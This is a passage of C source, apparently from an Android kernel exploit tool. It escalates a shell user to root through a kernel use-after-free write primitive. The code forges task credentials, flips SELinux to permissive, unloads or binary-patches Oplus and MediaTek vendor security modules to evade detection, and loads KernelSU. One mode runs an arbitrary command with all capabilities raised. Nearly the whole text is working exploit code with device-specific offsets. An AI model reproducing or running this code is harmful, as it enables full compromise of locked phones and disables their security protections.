		rc = found ? 0 : 2;
	}

	/* always put enforcing back */
	if (!kr64(S_SELINUX_STATE, &sel) && !(sel & 0xff)) {
		if (!do_write8(S_SELINUX_STATE, sel | 1UL, tname("kef")))
			printf("ksudboot: enforcing restored\n");
		else
			printf("ksudboot: enforcing restore FAILED\n");
	}
	wf(POW, "!hist:keys=common_pid:synthetic_val=val");
	return rc;
}


/* dumprm: raw hex dump of the module's read-mostly section, no %d casting */
static int mode_dumprm(void)
{
	unsigned long head = l2(L2_MODULES), node = 0, mod = 0, base = 0;
	unsigned long sec = 0;
	int i, k;

	if (kr64(head, &node)) return 1;
	for (i = 0; i < 8 && node && node != head; i++) {
		mod = node - MOD_LIST;
		if (module_named(mod, "kernelsu")) break;
		if (kr64(node, &node)) break;
	}
	if (!module_named(mod, "kernelsu")) { printf("dumprm: kernelsu not loaded\n"); return 2; }
	kr64(mod + MOD_CORE, &base);
	sec = mod_var_off("cached_su_sid");	/* offset of cached_su_sid */
	if (!sec) { printf("dumprm: cannot resolve section\n"); return 3; }
	sec -= 0x14;				/* section base */
	printf("dumprm: base=0x%lx sec=0x%lx (+cached_su_sid at +0x14)\n", base, sec);
	for (k = 0; k < 6; k++) {
		unsigned long v = 0;
		if (kr64(base + sec + (unsigned long)k * 8, &v) == 0)
			printf("  [+0x%02x] = 0x%016lx\n", k * 8, v);
	}
	return 0;
}

/* chk: read-only probe of the kernelsu allow_shell flag (no writes at all) */
static int mode_chk(void)
{
	unsigned long head = l2(L2_MODULES), node = 0, mod = 0, base = 0, v = 0;
	int i;
	if (kr64(head, &node)) return 1;
	for (i = 0; i < 8 && node && node != head; i++) {
		mod = node - MOD_LIST;
		if (module_named(mod, "kernelsu")) break;
		if (kr64(node, &node)) break;
	}
	if (!module_named(mod, "kernelsu")) { printf("chk: kernelsu not loaded\n"); return 2; }
	kr64(mod + MOD_CORE, &base);
	printf("chk: base=0x%lx\n", base);
	{
		unsigned long o_sh = mod_var_off("allow_shell");
		unsigned long o_cnt = mod_var_off("allow_list_count");
		unsigned long o_mgr = mod_var_off("ksu_manager_appid");
		unsigned long o_su = mod_var_off("cached_su_sid");
		printf("chk: offsets shell=0x%lx cnt=0x%lx mgr=0x%lx su=0x%lx\n", o_sh, o_cnt, o_mgr, o_su);
		if (o_sh && !kr64(base + o_sh, &v)) printf("chk: allow_shell=0x%lx\n", v & 0xff);
		if (o_cnt && !kr64(base + o_cnt, &v)) printf("chk: allow_list_count=%lu\n", v & 0xffff);
		if (o_mgr && !kr64(base + o_mgr, &v)) printf("chk: manager_appid=%d\n", (int)(v & 0xffffffff));
		if (o_su && !kr64(base + o_su, &v)) printf("chk: cached_su_sid=%d\n", (int)(v & 0xffffffff));
	}
	if (!kr64(base + 0x6f3e0, &v)) printf("chk: manager_appid=%d\n", (int)(v & 0xffffffff));
	/* .data..read_mostly sits at rw offset 0x70070 */
	{
		int k;
		for (k = 0; k < 6; k++) {
			unsigned long w = 0;
			if (kr64(base + 0x70070 + k * 8, &w)) break;
			printf("chk: rm[%d] @0x%lx = 0x%08lx %lu\n", k, 0x70070 + k * 8, w & 0xffffffff, w & 0xffffffff);
		}
	}
	if (!kr64(base + 0x70084, &v)) printf("chk: cached_su_sid=%d\n", (int)(v & 0xffffffff));
	if (!kr64(base + 0x7008c, &v)) printf("chk: cached_init_sid=%d\n", (int)(v & 0xffffffff));
	if (!kr64(base + 0x70088, &v)) printf("chk: cached_zygote_sid=%d\n", (int)(v & 0xffffffff));
	{
		char pbuf[40];
		if (!kread(base + 0x45738, (unsigned char *)pbuf, 32)) {
			pbuf[31] = 0;
			printf("chk: manager_apk_path='%s'\n", pbuf);
		}
	}
	return 0;
}

/* Runtime module-symbol lookup via /proc/kallsyms.  This is a cross-check
 * for mod_var_off(): module data symbols appear once the .ko is loaded, and
 * the engine already runs with CAP_SYSLOG while the permissive window is on.
 * Returns 0 if hidden/not present (then callers fall back to ELF layout). */
static unsigned long kallsyms_mod_addr(const char *want)
{
	FILE *f = fopen("/proc/kallsyms", "r");
	char line[512], addr[32], type, name[256], mod[80];
	unsigned long found = 0;
	if (!f) return 0;
	while (fgets(line, sizeof line, f)) {
		if (sscanf(line, "%31s %c %255s %79s", addr, &type, name, mod) != 4)
			continue;
		if (mod[0] != '[' || strcmp(name, want)) continue;
		found = strtoul(addr, NULL, 16);
		if (found) break;
	}
	fclose(f);
	return found;
}

/* The module's internal ksu_cred is the cred used by sucompat's access()/
 * stat() path.  Its uid must be 0 there; our FSUID-only process cred keeps
 * uid=2000, so this post-load write is what makes `su` reachable.  It is a
 * module-internal cred, not our euid. */
static void ksu_fix_cred(unsigned long base)
{
	unsigned long o = mod_var_off("ksu_cred"), kcred = 0, kuid = 0;
	unsigned long run = kallsyms_mod_addr("ksu_cred");
	unsigned long addr = run;
	if (!addr && base && o) addr = base + o;
	if (!addr || kr64(addr, &kcred) || !kcred) {
		printf("ksu: ksu_cred unresolved (base=0x%lx off=0x%lx runtime=0x%lx)\n",
		       base, o, run);
		return;
	}
	kr64(kcred + 4, &kuid);
	if ((kuid & 0xffffffffUL) == 0) {
		printf("ksu: ksu_cred=0x%lx uid already 0\n", kcred);
	} else {
		printf("ksu: ksu_cred=0x%lx uid=0x%x -> uid/gid 0\n",
		       kcred, (unsigned)(kuid & 0xffffffffUL));
		g_cred_sentinel = 0;
		if (do_write8(kcred + 4, 0, tname("kcuid")) == 0)
			printf("ksu: ksu_cred uid=0 done\n");
		else
			printf("ksu: ksu_cred uid=0 write FAILED\n");
		g_cred_sentinel = 1;
	}
	/* CAPS-ONLY keeps fsuid/fsgid=2000 in our task cred; KSU's internal
	 * sucompat cred still wants a root file view, so set its fsuid/fsgid
	 * to 0 as well.  This is the module's cred, not our task's cred. */
	if (g_caps_only) {
		unsigned long kfs = 0;
		kr64(kcred + 0x1c, &kfs);
		if ((kfs & 0xffffffffUL) == 0)
			printf("ksu: ksu_cred fsuid already 0\n");
		else {
			printf("ksu: ksu_cred fsuid=0x%x -> fsuid/fsgid 0\n",
			       (unsigned)(kfs & 0xffffffffUL));
			g_cred_sentinel = 0;
			if (do_write8(kcred + 0x1c, 0, tname("kcfuid")) == 0)
				printf("ksu: ksu_cred fsuid=0 done\n");
			else
				printf("ksu: ksu_cred fsuid=0 write FAILED\n");
			g_cred_sentinel = 1;
		}
	}
}
static void ksu_print_state(unsigned long base)
{
	unsigned long o_su = mod_var_off("cached_su_sid"), v = 0;
	unsigned long o_mgr = mod_var_off("ksu_manager_appid"), m = 0;
	unsigned long a_su = kallsyms_mod_addr("cached_su_sid");
	unsigned long a_mgr = kallsyms_mod_addr("ksu_manager_appid");
	if (!a_su && base && o_su) a_su = base + o_su;
	if (!a_mgr && base && o_mgr) a_mgr = base + o_mgr;
	if (a_su && !kr64(a_su, &v))
		printf("ksu: cached_su_sid=%d\n", (int)(v & 0xffffffff));
	if (a_mgr && !kr64(a_mgr, &m))
		printf("ksu: manager_appid=%d\n", (int)(m & 0xffffffff));
}
static void ksu_restore_enforcing(void)
{
	unsigned long sel = 0;
	if (!kr64(S_SELINUX_STATE, &sel) && !(sel & 0xff)) {
		if (do_write8(S_SELINUX_STATE, sel | 1UL, tname("kef")) == 0)
			printf("ksu: enforcing restored after abort\n");
		else
			printf("ksu: enforcing restore FAILED after abort\n");
	}
}
/* Oplus/ColorOS on a locked bootloader keeps oplus_secure_guard_new loaded.
 * It sends a kevent at root_check and intercepts /data/adb/ksud execve
 * (public uhidroot: docs/supported-devices.md §11).  Unload it in the brief
 * permissive window, before KSU or any ksud exec; abort if it survives. */
/* The PJW110 ColorOS 16 vendor_boot modules.load loads a split guard stack:
 * oplus_security_guard (root_check/execve_block) -> oplus_secure_harden ->
 * oplus_security_keventupload.  Newer Oplus builds use one
 * oplus_secure_guard_new.  Order is reverse dependency order. */
static int guard_prio(const char *n)
{
	if (!strncmp(n, "oplus_security_guard", 20)) return 0;
	if (!strncmp(n, "oplus_secure_guard_new", 22)) return 1;
	if (!strncmp(n, "oplus_secure_guard", 18)) return 2;
	if (!strncmp(n, "oplus_secure_harden", 19)) return 3;
	if (!strncmp(n, "oplus_security_keventupload", 27)) return 4;
	if (!strncmp(n, "oplus_secure_common", 19)) return 5;
	return 99;
}
static int guard_collect(char names[][256], int max)
{
	struct dirent *de;
	DIR *d = opendir("/sys/module");
	int n = 0;
	if (d) {
		while ((de = readdir(d)) != NULL) {
			if (guard_prio(de->d_name) < 99 && n < max)
				snprintf(names[n++], 256, "%s", de->d_name);
		}
		closedir(d);
		return n;
	}
	{
		FILE *f = fopen("/proc/modules", "r");
		char line[512], nm[256];
		if (!f) return -1;
		while (fgets(line, sizeof line, f)) {
			if (sscanf(line, "%255s", nm) != 1) continue;
			if (guard_prio(nm) < 99 && n < max)
				snprintf(names[n++], 256, "%s", nm);
		}
		fclose(f);
	}
	return n;
}
static int oplus_guard_unload(void)
{
	char names[8][256];
	int n, i, left;
	n = guard_collect(names, 8);
	if (n < 0) {
		printf("ksu: guard unload FAILED: cannot scan /sys/module or /proc/modules\n");
		return -1;
	}
	if (!n) {
		printf("ksu: guard not loaded\n");
		return 0;
	}
	for (i = 0; i < n; i++) {
		int j;
		for (j = i + 1; j < n; j++) {
			if (guard_prio(names[j]) < guard_prio(names[i])) {
				char t[256];
				memcpy(t, names[i], 256);
				memcpy(names[i], names[j], 256);
				memcpy(names[j], t, 256);
			}
		}
	}
	for (i = 0; i < n; i++) {
		errno = 0;
		if (syscall(SYS_delete_module, names[i], O_NONBLOCK) == 0)
			printf("ksu: guard unloaded: %s\n", names[i]);
		else
			printf("ksu: guard remove error: %s errno=%d\n", names[i], errno);
	}
	left = guard_collect(names, 8);
	if (left) {
		printf("ksu: guard unload FAILED: %d guard module(s) still loaded\n", left < 0 ? 1 : left);
		return -1;
	}
	printf("ksu: guard left: 0\n");
	return 0;
}
/* KSU-Next's selinux_hide builds its fake status page once at module_init, but
 * only if selinux_state.status_page already exists.  Reading the status file
 * makes the kernel allocate it; without this a detector sees the real
 * policyload (public uhidroot late-load.sh does the same). */
static void selinux_status_prewarm(void)
{
	char b[64];
	int fd = open("/sys/fs/selinux/status", O_RDONLY);
	if (fd < 0) {
		printf("ksu: selinux status prewarm FAILED errno=%d\n", errno);
		return;
	}
	(void)read(fd, b, sizeof b);
	close(fd);
	printf("ksu: selinux status page prewarmed\n");
}
/* ksu: the whole KernelSU bring-up in one run.
 *   swap(2) -> gate(1-2) -> permissive window(1) -> init_module
 *   -> allow_shell=1(1) -> restore enforcing(1)
 * KernelSU patches the policy for its su domain itself, so enforcing can go
 * back on as soon as the module is live. */
static int mode_ksu(void)
{
	struct oldcred old = {0};
	struct prep pb, pc, pe;
	unsigned long task = 0, cred = 0, sel = 0, base = 0, node = 0, namep = 0, mod = 0, v = 0;
	const char *ko = getenv("EK_KO") ? getenv("EK_KO") : "/data/local/tmp/ksu-rw.ko";
	char nm[32];
	int rc, i, ksu_state_done = 0;

	setsid();
	signal(SIGSEGV, on_sig); signal(SIGBUS, on_sig); signal(SIGABRT, on_sig);
	pin_cpu_auto();
	g_caps = 0x1ffffffffffUL;
	g_dbg = getenv("EK_DBG") ? 1 : 0;
	printf("ksu: pid=%d uid=%d ko=%s dbg=%d\n", getpid(), getuid(), ko, g_dbg);
	if (leftover_check()) return 9;
	printf("ksu: step leftover ok\n");
	wf(POW, "!hist:keys=common_pid:synthetic_val=val");
	wf(SYN, "cc_99235 int val");
	printf("ksu: step syn ok\n");
	for (i = 0; i < 5; i++) {
		if (find_task(&task) == 0) break;
		printf("ksu: task walk retry %d\n", i + 1);
		usleep(50000);
	}
	if (!task) { printf("ksu: find_task failed\n"); return 1; }
	printf("ksu: step task=0x%lx\n", task);
	if (kr64(task + T_CRED, &cred) || !cred) { printf("ksu: cred read failed\n"); return 1; }
	printf("ksu: step cred=0x%lx\n", cred);
	old.ptr = cred;
	kr64(cred + C_SECURITY, &old.security);
	kr64(cred + C_USER, &old.user);
	kr64(cred + C_USER_NS, &old.user_ns);
	kr64(cred + C_UCOUNTS, &old.ucounts);
	kr64(cred + C_GROUP, &old.group);
	/* ksu_cred = prepare_creds() at module init copies this forged cred.
	 * sucompat's access() path uses the REAL uid: access_override_creds()
	 * sets fsuid=uid and clears effective caps when uid != 0.  Set the
	 * forged cred's real uid to 0 while keeping euid=0xE0005 (vr only kills
	 * euid==0); point cred->user at init_task's root_user so vr's
	 * user+0x50==uid check also holds. */
	if (g_fsuid_only || g_caps_only) {
		/* Stealth paths: keep every UID/GID field (uid, euid, suid, ...)
		 * as the shell's and add capabilities only.  FSUID-only also sets
		 * fsuid=0.  CAPS-only keeps fsuid too, because MediaTek MKP's
		 * task_cred sharebuf records/comparses fsuid and would trigger its
		 * policy 4 panic otherwise.  KSU's module-init cred therefore has
		 * the shell's uid/euid; its internal ksu_cred uid (and fsuid) is
		 * fixed after load by ksu_fix_cred(). */
		unsigned char sb[4] = {0};
		g_realuid0 = 0;
		if (kread(cred + 0x04, (unsigned char *)old.id, 32) ||
		    kread(cred + 0x24, sb, 4)) {
			printf("ksu: fsuid-only: cred id read failed\n");
			return 1;
		}
		memcpy(&old.securebits, sb, 4);
		if (g_caps_only)
			printf("ksu: caps-only: uid=%u euid=%u fsuid=%u securebits=0x%x\n",
			       old.id[0], old.id[4], old.id[6], old.securebits);
		else
			printf("ksu: fsuid-only: uid=%u euid=%u fsuid=%u securebits=0x%x\n",
			       old.id[0], old.id[4], old.id[6], old.securebits);
	} else {
		unsigned long ic = 0, ru = 0;
		if (kr64(S_INIT_TASK + T_CRED, &ic) == 0 && ic &&
		    kr64(ic + C_USER, &ru) == 0 && ru) {
			old.user = ru;
			g_realuid0 = 1;
			printf("ksu: real uid=0, user=root_user(0x%lx)\n", ru);
		} else {
			printf("ksu: root_user lookup failed, real uid stays 0xE0005\n");
		}
	}
	if (arm_oktf()) return 1;
	/* 1) root creds */
	if (do_prep(&pb, tname("kb"), task + T_REAL_CRED, 1, &old, 1)) return 1;
	do_fire(&pb);
	if (do_prep(&pc, tname("kc"), task + T_CRED, pb.pay + CRED_OFF, &old, 0)) return 1;
	do_fire(&pc);
	printf("ksu: creds uid=%u euid=%u fsuid=%u\n",
	       (unsigned)getuid(), (unsigned)geteuid(), getfsuid());

	/* Vendor-guard neutralisation by helper modules instead of UAF stores:
	 * both run in kernel context, so they are deterministic and free of the
	 * reclaim lottery.  They need the gate cleared (done above) to load. */
	/* 3) permissive window, then load */
	if (!kr64(S_SELINUX_STATE, &sel) && (sel & 0xff) &&
	    do_prep(&pe, tname("ke"), S_SELINUX_STATE, sel & ~0xffUL, &old, 0) == 0)
		do_fire(&pe);
	if (oplus_guard_unload()) {
		ksu_restore_enforcing();
		return 3;
	}
	selinux_status_prewarm();
	/* 2) reference REGISTER_ONLY: when kernelsu is already live, skip the gate
	 * and init_module entirely (a full GKI load is ~60 s of kernel relinking) */
	{
		FILE *mf = fopen("/proc/modules", "r");
		char ln[256];
		int present = 0;
		if (mf) {
			while (fgets(ln, sizeof ln, mf)) if (!strncmp(ln, "kernelsu", 8)) present = 1;
			fclose(mf);
		}
		if (present) {
			printf("ksu: kernelsu already live, register-only\n");
			goto register_only;
		}
	}
	/* dynamic_events needs permissive, so this goes after setenforce 0.
	 * From here on we are root with full caps: switch to the kprobe reader so
	 * verification stops allocating a 2024-byte hist_trigger_data, i.e. the
	 * very object we are trying to reclaim. */
	if (!getenv("EK_NOAUTOFAST")) {
		g_kfast_force = 1;
		if (kfast_init() == 0)
			printf("ksu: fast reader enabled for the remaining writes\n");
		else
			printf("ksu: fast reader unavailable, staying on the slow path\n");
	}
	/* 2) vendor module gate */
	g_gate_ko = ko;
	if (!getenv("EK_NOGATE")) {
		int gr = gate_clear();
		if (gr < 0) {
			printf("ksu: gate did NOT open, aborting before any module load\n");
			g_gate_ko = NULL;
			ksu_restore_enforcing();
			return 3;
		}
		printf("ksu: gate cleared (%d slot(s))\n", gr);
	} else {
		printf("ksu: gate clear skipped (EK_NOGATE)\n");
	}
	g_gate_ko = NULL;
	/* The manager is identified by the LKM's compiled-in package name and
	 * signature scan, so no file is needed for KernelSU/FinaSU/BakaSU or the
	 * current SukiSU Nova.  The old code wrote a plain-text package name to
	 * /data/adb/ksu/.dynamic_managers, but SukiSU's file is a binary blob
	 * (magic 0x4d534b44) and the official KernelSU kernel ignores it
	 * entirely.  Keep the old behaviour behind EK_MGR_DYNAMIC for experiments
	 * only; it is not part of multi-manager support. */
	{
		const char *pkg = getenv("EK_MGR") ? getenv("EK_MGR") : "me.weishu.kernelsu";
		printf("ksu: manager pkg=%s (LKM matches installed packages)\n", pkg);
		if (getenv("EK_MGR_DYNAMIC")) {
			int r1 = mkdir("/data/adb", 0700);
			int e1 = errno;
			int r2 = mkdir("/data/adb/ksu", 0700);
			int e2 = errno;
			int fd = open("/data/adb/ksu/.dynamic_managers", O_WRONLY | O_CREAT | O_TRUNC, 0600);
			printf("ksu: mkdir adb=%d/%d ksu=%d/%d fd=%d\n", r1, e1, r2, e2, fd);
			if (fd >= 0) {
				char line[128];
				int n = snprintf(line, sizeof line, "%s\n", pkg);
				if (write(fd, line, (size_t)n) == n) printf("ksu: dynamic_managers <- %s\n", pkg);
				close(fd);
			}
		}
	}
	configure_manager_modargs(ko);
	rc = try_module(ko);
	if (!getenv("EK_NOPATCH") && g_helpers) {
		const char *vp = getenv("EK_VRPATCH") ? getenv("EK_VRPATCH") : "/data/local/tmp/vrpatch.ko";
		const char *hp = getenv("EK_HDPATCH") ? getenv("EK_HDPATCH") : "/data/local/tmp/hdpatch-5.15.ko";
		/* both modules locate their target themselves via find_module(), so
		 * kptr_restrict hiding /proc/modules bases does not matter */
		static char vargs[] = "mod_core_base_off=0x180 vr_off=0x2ecc vr_cred_off=0x9fc";
		static char hargs[512];
		unsigned long kptr_rt = 0;
		if (ksym_get("kptr_restrict", &kptr_rt) != 0) kptr_rt = 0;
		/* Keep the original branch: only the store is replaced with
		 * str wzr,[x8]. Replacing the branch pair with a fixed word would
		 * send site 2's 0x17ffffe6 branch to the wrong target. */
		snprintf(hargs, sizeof hargs,
			"mod_name=hooks_defend mod_core_base_off=0x180 "
			"patch_off=0x9e4 patch_off2=0x8a8 patch_off3=0xb20 "
			"expect0=0xb9000100 expect1=0x17ffffe8 "
			"expect20=0xb9000100 expect21=0x17ffffe6 "
			"expect30=0xb9000100 expect31=0x17ffffe8 "
			"insn0=0xb900011f insn1=0 "
			"kptr_addr=0x%lx", kptr_rt);
		g_modargs = vargs;
		if (try_module(vp) == 0) {
			g_vr_patched = 1;
			printf("ksu: vrpatch loaded\n");
		} else {
			printf("ksu: vrpatch failed\n");
		}
		g_modargs = hargs;
		if (try_module(hp) == 0)
			printf("ksu: hdpatch loaded (kptr_restrict handlers patched)\n");
		else
			printf("ksu: hdpatch failed\n");
		g_modargs = "allow_shell=1 bundled=1";
	}
	if (rc) { printf("ksu: load rc=%d, trying after gate retry\n", rc); gate_clear(); configure_manager_modargs(ko); rc = try_module(ko); }
	printf("ksu: load rc=%d\n", rc);
	/* Find the just-loaded module before touching its internals.  The old
	 * code used base=0 here, so the ksu_cred uid fix silently read a low
	 * address and never ran; FSUID-only makes that latent bug visible. */
	if (rc == 0) {
		if (find_module("kernelsu", &base)) {
			printf("ksu: module base unresolved\n");
		} else {
			printf("ksu: module base=0x%lx\n", base);
			ksu_print_state(base);
			ksu_fix_cred(base);
			ksu_state_done = 1;
		}
	}
	/* The reference project's forensics on this 5.15.197 vr.ko found
	 * __tracepoint_sys_exit->funcs already NULL (vr registers no sys_exit
	 * probe here): zeroing it is an empty write that only costs a UAF
	 * round.  Keep it behind EK_VRWOFF for older vr builds. */
	if (rc == 0 && !g_vr_patched && getenv("EK_VRWOFF")) {
		/* vr.ko hooks __tracepoint_sys_exit (funcs at +0x40 on 5.15) and kills what
		 * it considers root; zeroing that pointer disarms it with one 8-byte write
		 * (offsets from the device profile). */
		{
			unsigned long tpv = 0;
			if (ksym_get("__tracepoint_sys_exit", &tpv) == 0 && tpv) {
				if (do_write8(tpv + 0x40, 0, tname("vroff")) == 0)
					printf("ksu: vr disarmed (tp=0x%lx)\n", tpv);
				else
					printf("ksu: vr disarm FAILED\n");
			} else {
				printf("ksu: __tracepoint_sys_exit unresolved, vr left armed\n");
			}
		}
	}
	if (rc) {
		printf("ksu: load FAILED rc=%d\n", rc);
		ksu_restore_enforcing();
		for (;;) sleep(600);
	}
	/* Only the fresh-load path is still permissive here; register-only reuses
	 * an already-loaded module and must not rewrite /data/adb/ksud under
	 * enforcing (a failed install could leave su without its ksud). */
	deploy_manager_ksud();
register_only:
	/* 4) allow_shell = 1 inside the module (tail of the modules list) */
	if (!kr64(l2(L2_MODULES), &node)) {
		for (i = 0; i < 8 && node && node != l2(L2_MODULES); i++) {
			mod = node - MOD_LIST;
			nm[0] = 0;
			if (module_named(mod, "kernelsu")) break;
			if (kr64(node, &node)) break;
		}
		if (module_named(mod, "kernelsu") && !kr64(mod + MOD_CORE, &base) && base) {
			/* Offsets inside the module must come from the .ko ELF symbol
			 * layout (mod_var_off).  The old SukiSU constants
			 * (bss=base+0x44618, allow_shell=+0x27a0, mgr=+0x6f3e0) are
			 * wrong for the official kernelsu.ko: when the sysfs section
			 * read failed we fell back to base+0x44618, read a garbage
			 * count=0 that passed the sanity check, then wrote allow_shell
			 * at base+0x46db8 -> unrelated kernel memory -> panic/reboot
			 * (measured 2026-12-15 after a successful load).
			 * allow_shell=1 is already a module parameter at load time, so
			 * the post-load write is opt-in only (EK_ALLOW_WRITE). */
			printf("ksu: module base=0x%lx\n", base);
			if (!ksu_state_done) {
				ksu_print_state(base);
				ksu_fix_cred(base);
			}
			if (getenv("EK_MGR_WRITE")) {
				unsigned long o_mgr = mod_var_off("ksu_manager_appid");
				unsigned long mu = getenv("EK_MGR_UID") ? strtoul(getenv("EK_MGR_UID"), 0, 0) : 10396;
				unsigned long cur = 0;
				if (!o_mgr || kr64(base + o_mgr, &cur)) {
					printf("ksu: manager_appid offset unresolved, skip\n");
				} else {
					printf("ksu: manager_appid was %d\n", (int)(cur & 0xffffffff));
					if ((cur & 0xffffffffUL) != mu) {
						g_cred_sentinel = 0;
						if (!do_write8(base + o_mgr, (cur & ~0xffffffffUL) | mu, tname("mgr")))
							printf("ksu: manager_appid set to %lu\n", mu);
						g_cred_sentinel = 1;
						if (!kr64(base + o_mgr, &cur)) printf("ksu: manager_appid now %d\n", (int)(cur & 0xffffffff));
					}
				}
			}
			if (getenv("EK_ALLOW_WRITE")) {
				unsigned long o_shell = mod_var_off("allow_shell");
				if (!o_shell || kr64(base + o_shell, &v)) {
					printf("ksu: allow_shell offset unresolved, skip\n");
				} else {
					printf("ksu: allow_shell word=0x%lx\n", v);
					if (!(v & 1UL)) {
						g_cred_sentinel = 0;	/* V=1 is a literal flag here */
						if (!do_write8(base + o_shell, v | 1UL, tname("kas")))
							printf("ksu: allow_shell set\n");
						g_cred_sentinel = 1;
					}
				}
			}
		} else printf("ksu: module not found in list (last=%s)\n", nm);
	}
	/* Drop the persistent kprobe while still permissive.  Every remaining
	 * kernel read below falls back to the slow path and is followed by the
	 * tracefs cleanup in the final block. */
	if (g_kfast == 1) { kfast_cleanup(); printf("ksu: kfast cleanup done\n"); }
	pfast_cleanup();
	/* 5) enforcing back on: KernelSU patched the policy already */
	if (!kr64(S_SELINUX_STATE, &sel) && !(sel & 0xff)) {
		if (!do_write8(S_SELINUX_STATE, sel | 1UL, tname("kef"))) printf("ksu: enforcing restored\n");
	}
	{
		unsigned long q = 9, en = 9, u = (unsigned)getuid();
		unsigned long eu = (unsigned)geteuid(), fu = getfsuid();
		if (!kr64(S_SELINUX_STATE, &q)) en = q & 0xff;
		/* trigger/synthetic files are 0666, so this works after Enforcing is
		 * restored.  The final read above may have re-created hbv. */
		clean_hbv_hist();
		wf(POW, "!hist:keys=common_pid:synthetic_val=val");
		wf(SYN, "!cc_99235");
		wf(SYN, "!hbv");
		printf("ksu: done uid=%lu euid=%lu fsuid=%lu enforce=%lu\n", u, eu, fu, en);
		printf("ksu: tracefs cleanup done\n");
	}
	for (;;) sleep(600);
	return 0;
}

static int mode_uid0s(void)
{
	struct oldcred old = {0};
	struct prep pb, pc;
	unsigned long task = 0, cred = 0, v = 0;

	setsid();
	signal(SIGSEGV, on_sig); signal(SIGBUS, on_sig); signal(SIGABRT, on_sig);
	pin_cpu_auto();
	g_caps = 0x1ffffffffffUL;
	printf("uid0s: pid=%d uid=%d\n", getpid(), getuid());
	if (leftover_check()) return 9;
	wf(SYN, "cc_99235 int val");
	if (find_task(&task)) return 1;
	if (kr64(task + T_CRED, &cred) || !cred) return 1;
	old.ptr = cred;
	kr64(cred + C_SECURITY, &old.security);
	kr64(cred + C_USER, &old.user);
	kr64(cred + C_USER_NS, &old.user_ns);
	kr64(cred + C_UCOUNTS, &old.ucounts);
	kr64(cred + C_GROUP, &old.group);
	if (!old.user || kr64(old.user + 0x50, &v)) { printf("uid0s: user read failed\n"); return 1; }
	printf("uid0s: user=0x%lx user->uid=%lu\n", old.user, v & 0xffffffff);
	if (arm_oktf()) return 1;
	/* 1) make user->uid == 0 (also clears locked_vm, unused for us) */
	if (do_write8(old.user + 0x50, 0, tname("usruid"))) return 2;
	if (!kr64(old.user + 0x50, &v)) printf("uid0s: user->uid now %lu\n", v & 0xffffffff);
	/* 2) swap to a uid-0 fake cred */
	g_uid0 = 1;
	if (do_prep(&pb, tname("u0b"), task + T_REAL_CRED, 1, &old, 1)) return 3;
	do_fire(&pb);
	if (do_prep(&pc, tname("u0c"), task + T_CRED, pb.pay + CRED_OFF, &old, 0)) return 3;
	do_fire(&pc);
	printf("uid0s: getuid=%u euid=%u\n", (unsigned)getuid(), (unsigned)geteuid());
	if (getenv("EK_PERM")) {
		struct prep pe;
		unsigned long sel = 0;
		int tries;
		for (tries = 0; tries < 3 && kr64(S_SELINUX_STATE, &sel); tries++) usleep(50000);
		printf("uid0s: selinux_state=0x%lx\n", sel);
		if ((sel & 0xff) &&
		    do_prep(&pe, tname("u0e"), S_SELINUX_STATE, sel & ~0xffUL, &old, 0) == 0) {
			do_fire(&pe);
			printf("uid0s: permissive on\n");
		}
	}
	if (getenv("EK_CMD")) {
		pid_t pid = fork();
		int st = 0;
		if (pid == 0) {
			char *argv[] = { (char *)"/system/bin/sh", (char *)"-c", getenv("EK_CMD"), NULL };
			char *envp[] = { (char *)"PATH=/system/bin:/system/xbin:/data/local/tmp", NULL };
			int c;
			prctl(PR_SET_NO_NEW_PRIVS, 0, 0, 0, 0);
			for (c = 0; c <= 40; c++)
				(void)prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_RAISE, c, 0, 0);
			execve("/system/bin/sh", argv, envp);
			_exit(127);
		}
		waitpid(pid, &st, 0);
		printf("uid0s: child status=0x%x\n", st);
	}
	for (;;) sleep(600);
	return 0;
}

static int mode_vendor(void)
{
	struct oldcred old = {0};
	struct prep pb, pc, pe;
	unsigned long task = 0, cred = 0, vr = 0, hd = 0, v = 0, sel = 0;
	static const unsigned long hd_off[3] = { 0x9e4, 0x8a8, 0xb20 };

	setsid();
	signal(SIGSEGV, on_sig); signal(SIGBUS, on_sig); signal(SIGABRT, on_sig);
	pin_cpu_auto();
	g_caps = 0x1ffffffffffUL;
	printf("vendor: pid=%d uid=%d\n", getpid(), getuid());
	if (leftover_check()) return 9;
	wf(SYN, "cc_99235 int val");
	if (find_task(&task)) return 1;
	if (kr64(task + T_CRED, &cred) || !cred) return 1;
	old.ptr = cred;
	kr64(cred + C_SECURITY, &old.security);
	kr64(cred + C_USER, &old.user);
	kr64(cred + C_USER_NS, &old.user_ns);
	kr64(cred + C_UCOUNTS, &old.ucounts);
	kr64(cred + C_GROUP, &old.group);
	if (arm_oktf()) return 1;
	/* 1) root creds (uid stays 917509 so vr.ko does not fire yet) */
	if (do_prep(&pb, tname("vdb"), task + T_REAL_CRED, 1, &old, 1)) return 1;
	do_fire(&pb);
	if (do_prep(&pc, tname("vdc"), task + T_CRED, pb.pay + CRED_OFF, &old, 0)) return 1;
	do_fire(&pc);
	printf("vendor: creds done uid=%u\n", (unsigned)getuid());
	/* /proc/modules masks the base unless the reader holds CAP_SYSLOG, which
	 * the swapped cred now does - one file read instead of a 438-module walk */
	vr = module_base_proc("vr");
	printf("vendor: vr=0x%lx\n", vr);
	if (!vr) { printf("vendor: vr.ko base unknown, abort (no uid 0)\n"); for (;;) sleep(600); }
	/* 2) permissive window so sysfs sections are readable */
	if (!kr64(S_SELINUX_STATE, &sel) && (sel & 0xff) &&
	    do_prep(&pe, tname("vde"), S_SELINUX_STATE, sel & ~0xffUL, &old, 0) == 0)
		do_fire(&pe);
	/* 3) patch the guards */
	hd = module_base_proc("hooks_defend");
	if (!hd && getenv("EK_HD")) (void)find_module("hooks_defend", &hd);
	printf("vendor: hd=0x%lx\n", hd);
	if (vr) {
		if (do_write8(vr + VR_DETECT, RET0, tname("vrd"))) return 3;
		if (do_write8(vr + VR_CREDCHK, RET0, tname("vrc"))) return 3;
		printf("vendor: vr.ko neutralised\n");
	}
	if (hd && getenv("EK_HD")) {
		int i;
		for (i = 0; i < 3; i++) {
			if (!kr64(hd + hd_off[i], &v)) printf("vendor: hd+0x%lx=0x%lx\n", hd_off[i], v);
			if (do_write8(hd + hd_off[i], 0xb9000100UL, tname("hd"))) return 4;
		}
		printf("vendor: hooks_defend patched\n");
	}
	/* 4) uid 0 through a second swap - only if vr.ko can no longer kill us */
	if (!vr) { printf("vendor: vr.ko not patched, refusing uid 0\n"); for (;;) sleep(600); }
	g_uid0 = 1;
	{
		struct prep qb, qc;
		if (do_prep(&qb, tname("u0b"), task + T_REAL_CRED, 1, &old, 1)) return 6;
